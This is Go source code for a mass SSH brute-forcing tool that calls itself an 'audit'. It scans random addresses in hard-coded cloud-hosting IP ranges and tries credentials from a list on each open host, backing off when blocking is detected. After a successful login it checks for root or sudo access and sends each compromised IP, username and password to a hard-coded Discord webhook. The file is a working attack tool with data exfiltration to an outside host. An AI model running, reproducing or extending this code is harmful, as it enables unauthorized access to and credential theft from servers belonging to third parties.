package main

import (
	"bufio"
	"fmt"
	"math/rand"
	"encoding/json"
	"net"
	"net/http"
	"os"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/crypto/ssh"
)

const webhookURL = "https://discord.com/api/webhooks/1486011457563918367/MAHSne40oDuxV9DvYwlRYZ3PvUIKQSsoPjAcJ41voDNtlLvlDmL8qjAGLyyWdXvklANx"

type WebhookPayload struct {
	Content string `json:"content"`
}

const (
	Reset  = "\033[0m"
	Red    = "\033[31m"
	Green  = "\033[32m"
	Yellow = "\033[33m"
	Cyan   = "\033[36m"
	Bold   = "\033[1m"
	Dim    = "\033[2m"
	Mag    = "\033[35m"
)

type Cred struct{ User, Pass string }

type Result struct {
	IP       string
	User     string
	Pass     string
	OS       string
	HasRoot  bool
	Hostname string
}

var (
	totalAttempts uint64
	totalHits     uint64
	totalScanned  uint64
	totalAlive    uint64
	startTime     time.Time
	successFile   *os.File
	successMu     sync.Mutex
	hitIPs        sync.Map // concurrent-safe map for dedup
	credList      []Cred
)

var serverRanges = []string{
	"45.33.0.0/16", "139.162.0.0/16", "45.79.0.0/16", "172.104.0.0/16",
	"178.79.128.0/17", "192.81.128.0/17", "104.237.128.0/17",
	"159.65.0.0/16", "167.71.0.0/16", "167.172.0.0/16", "134.209.0.0/16",
	"161.35.0.0/16", "64.225.0.0/16", "138.197.0.0/16", "137.184.0.0/16",
	"143.198.0.0/16", "157.245.0.0/16", "188.166.0.0/16", "206.189.0.0/16",
	"209.97.128.0/17", "46.101.0.0/16", "128.199.0.0/16", "178.128.0.0/16",
	"5.161.0.0/16", "116.203.0.0/16", "49.12.0.0/16", "168.119.0.0/16",
	"135.181.0.0/16", "65.108.0.0/16", "95.216.0.0/16", "65.21.0.0/16",
	"142.132.0.0/16", "5.75.128.0/17",
	"45.136.130.0/24", "45.136.131.0/24", "38.34.179.0/24",
	"38.145.208.0/24", "38.145.218.0/24", "38.145.220.0/24", "38.145.203.0/24",
	"103.0.0.0/11", "154.0.0.0/12", "185.0.0.0/12", "193.0.0.0/12",
	"51.77.0.0/16", "51.79.0.0/16", "51.68.0.0/16", "51.38.0.0/16",
	"54.36.0.0/16", "141.95.0.0/16",
	"198.211.96.0/19", "174.138.0.0/16", "146.190.0.0/16", "162.243.0.0/16",
}

func main() {
	rand.Seed(time.Now().UnixNano())
	startTime = time.Now()

	fmt.Printf("%s%s+==============================================================+%s\n", Bold, Cyan, Reset)
	fmt.Printf("%s%s|  SSH AUDIT v9.0 | DEBIAN/UBUNTU HUNTER | NEVER STALLS       |%s\n", Bold, Cyan, Reset)
	fmt.Printf("%s%s+==============================================================+%s\n", Bold, Cyan, Reset)

	var err error
	successFile, err = os.OpenFile("success.txt", os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		fmt.Printf("%s[-] Cannot open success.txt: %v%s\n", Red, err, Reset)
		return
	}
	defer successFile.Close()

	creds, err := readLines("creds.txt")
	if err != nil {
		fmt.Printf("%s[-] Error loading creds.txt: %v%s\n", Red, err, Reset)
		return
	}

	for _, c := range creds {
		parts := strings.SplitN(c, ":", 2)
		if len(parts) == 2 {
			credList = append(credList, Cred{parts[0], parts[1]})
		}
	}

	fmt.Printf("%s[*] Credentials: %d | IP Ranges: %d%s\n", Green, len(credList), len(serverRanges), Reset)
	fmt.Printf("%s[*] Mode: Debian/Ubuntu Hunter | Root Access Check%s\n", Yellow, Reset)
	fmt.Printf("%s[*] 500 Scanner-Workers (scan + brute in one) | Never stalls%s\n", Yellow, Reset)
	fmt.Println("================================================================")

	// Channel for IPs to process (scan + brute all in one worker)
	ipChan := make(chan string, 5000)

	// Stats printer
	go func() {
		for {
			time.Sleep(5 * time.Second)
			elapsed := time.Since(startTime).Seconds()
			scn := atomic.LoadUint64(&totalScanned)
			alv := atomic.LoadUint64(&totalAlive)
			att := atomic.LoadUint64(&totalAttempts)
			hits := atomic.LoadUint64(&totalHits)
			fmt.Printf("\n%s%s[STATS %s] Scan: %d (%.0f/s) | SSH Open: %d | Auth: %d (%.0f/s) | ** HITS: %d **%s\n",
				Bold, Cyan, time.Since(startTime).Truncate(time.Second),
				scn, float64(scn)/elapsed, alv, att, float64(att)/elapsed, hits, Reset)
		}
	}()

	// 500 COMBINED WORKERS: each worker does scan + brute itself
	// No channel backpressure possible - each worker handles one IP at a time
	for i := 0; i < 500; i++ {
		go func() {
			for ip := range ipChan {
				processIP(ip)
			}
		}()
	}

	// IP GENERATOR - feeds endlessly, never blocks because workers consume fast
	fmt.Printf("%s[*] IP Generator ACTIVE - hunting Debian/Ubuntu servers...%s\n", Cyan, Reset)
	for {
		cidr := serverRanges[rand.Intn(len(serverRanges))]
		ips := genIPs(cidr, 50)
		for _, ip := range ips {
			ipChan <- ip
		}
	}
}

// processIP: one worker handles everything for one IP
// Max 100 attempts per IP, aborts on connection errors (fail2ban)
func processIP(ip string) {
	if _, found := hitIPs.Load(ip); found {
		return
	}

	// 1. Quick port scan
	atomic.AddUint64(&totalScanned, 1)
	if !portOpen(ip) {
		return
	}
	atomic.AddUint64(&totalAlive, 1)

	// 2. Try credentials - MAX 100 per IP, abort on connection failure
	connFails := 0
	maxAttempts := 100
	attempts := 0

	for _, c := range credList {
		if attempts >= maxAttempts {
			break // Move on to next IP
		}
		if connFails >= 3 {
			break // Server blocking us (fail2ban), move on
		}
		if _, found := hitIPs.Load(ip); found {
			return
		}

		attempts++
		atomic.AddUint64(&totalAttempts, 1)

		result, connErr := tryLogin(ip, c.User, c.Pass)

		if connErr {
			connFails++ // Connection failed, server might be blocking
			continue
		}
		connFails = 0 // Reset on successful connection

		if result != nil {
			if _, loaded := hitIPs.LoadOrStore(ip, true); loaded {
				return
			}

			atomic.AddUint64(&totalHits, 1)

			rootTag := "USER"
			if result.HasRoot {
				rootTag = "ROOT"
			}

			line := fmt.Sprintf("%s | %s:%s | OS: %s | %s | Host: %s",
				result.IP, result.User, result.Pass, result.OS, rootTag, result.Hostname)

			fmt.Printf("\n%s%s+================================================+%s\n", Bold, Green, Reset)
			fmt.Printf("%s%s|  VERIFIED HIT: %s%s\n", Bold, Green, result.IP, Reset)
			fmt.Printf("%s%s|  Creds: %s:%s%s\n", Bold, Green, result.User, result.Pass, Reset)
			fmt.Printf("%s%s|  OS: %s | Access: %s | Host: %s%s\n", Bold, Green, result.OS, rootTag, result.Hostname, Reset)
			fmt.Printf("%s%s+================================================+%s\n", Bold, Green, Reset)

			successMu.Lock()
			successFile.WriteString(line + "\n")
			successFile.Sync()
			successMu.Unlock()

			// Send to Discord
			go sendToDiscord(result)
			return
		}
	}
}

// tryLogin: attempts SSH login. Returns (result, wasConnectionError)
func tryLogin(ip, user, pass string) (*Result, bool) {
	config := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{ssh.Password(pass)},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         3 * time.Second,
	}

	conn, err := ssh.Dial("tcp", ip+":22", config)
	if err != nil {
		errStr := err.Error()
		// Auth failed = not a connection error, server is still responding
		if strings.Contains(errStr, "unable to authenticate") || strings.Contains(errStr, "handshake failed") {
			return nil, false
		}
		// Connection refused/timeout = server blocking us
		return nil, true
	}
	defer conn.Close()

	// Verify real shell
	idOut := runCmd(conn, "id")
	if !strings.Contains(idOut, "uid=") {
		return nil, false
	}

	// Check OS
	osOut := runCmd(conn, "cat /etc/os-release 2>/dev/null || cat /etc/issue 2>/dev/null")
	osLower := strings.ToLower(osOut)

	osName := ""
	switch {
	case strings.Contains(osLower, "ubuntu"):
		osName = "Ubuntu"
	case strings.Contains(osLower, "debian"):
		osName = "Debian"
	case strings.Contains(osLower, "kali"):
		osName = "Kali"
	case strings.Contains(osLower, "mint"):
		osName = "Mint"
	case strings.Contains(osLower, "pop"):
		osName = "Pop!_OS"
	case strings.Contains(osLower, "raspbian"):
		osName = "Raspbian"
	default:
		return nil, false
	}

	hostname := strings.TrimSpace(runCmd(conn, "hostname 2>/dev/null"))
	if hostname == "" {
		hostname = "unknown"
	}

	hasRoot := false
	if strings.Contains(idOut, "uid=0") {
		hasRoot = true
	}
	if !hasRoot {
		sudoOut := runCmd(conn, "sudo -n id 2>/dev/null")
		if strings.Contains(sudoOut, "uid=0") {
			hasRoot = true
		}
	}
	if !hasRoot {
		groupsOut := strings.ToLower(runCmd(conn, "groups 2>/dev/null"))
		if strings.Contains(groupsOut, "sudo") || strings.Contains(groupsOut, "wheel") || strings.Contains(groupsOut, "adm") {
			hasRoot = true
		}
	}

	return &Result{IP: ip, User: user, Pass: pass, OS: osName, HasRoot: hasRoot, Hostname: hostname}, false
}



func runCmd(conn *ssh.Client, cmd string) string {
	session, err := conn.NewSession()
	if err != nil {
		return ""
	}
	defer session.Close()
	out, err := session.CombinedOutput(cmd)
	if err != nil {
		return string(out)
	}
	return string(out)
}

func portOpen(ip string) bool {
	conn, err := net.DialTimeout("tcp", ip+":22", 2*time.Second)
	if err != nil {
		return false
	}
	conn.Close()
	return true
}

func genIPs(cidr string, count int) []string {
	_, ipNet, err := net.ParseCIDR(cidr)
	if err != nil {
		return nil
	}
	ones, bits := ipNet.Mask.Size()
	hostBits := bits - ones
	if hostBits <= 1 {
		return nil
	}
	maxHosts := uint64(1) << uint(hostBits)
	if maxHosts <= 2 {
		return nil
	}
	base := ip2u(ipNet.IP.To4())
	ips := make([]string, 0, count)
	for i := 0; i < count; i++ {
		off := uint32(rand.Int63n(int64(maxHosts-2))) + 1
		ips = append(ips, u2ip(base+off).String())
	}
	return ips
}

func ip2u(ip net.IP) uint32 {
	if len(ip) != 4 {
		return 0
	}
	return uint32(ip[0])<<24 | uint32(ip[1])<<16 | uint32(ip[2])<<8 | uint32(ip[3])
}
func u2ip(n uint32) net.IP {
	return net.IPv4(byte(n>>24), byte(n>>16), byte(n>>8), byte(n))
}

func sendToDiscord(res *Result) {
	rootTag := "USER"
	if res.HasRoot {
		rootTag = "ROOT"
	}

	content := fmt.Sprintf("🚀 **SSH HIT FOUND!**\n```\nIP: %s\nUser: %s\nPass: %s\nOS: %s\nPriv: %s\nHost: %s\n```",
		res.IP, res.User, res.Pass, res.OS, rootTag, res.Hostname)

	payload := WebhookPayload{Content: content}
	data, err := json.Marshal(payload)
	if err != nil {
		return
	}

	resp, err := http.Post(webhookURL, "application/json", strings.NewReader(string(data)))
	if err != nil {
		return
	}
	defer resp.Body.Close()
}

func readLines(path string) ([]string, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	var lines []string
	s := bufio.NewScanner(f)
	for s.Scan() {
		l := strings.TrimSpace(s.Text())
		if l != "" && !strings.HasPrefix(l, "#") {
			lines = append(lines, l)
		}
	}
	return lines, s.Err()
}
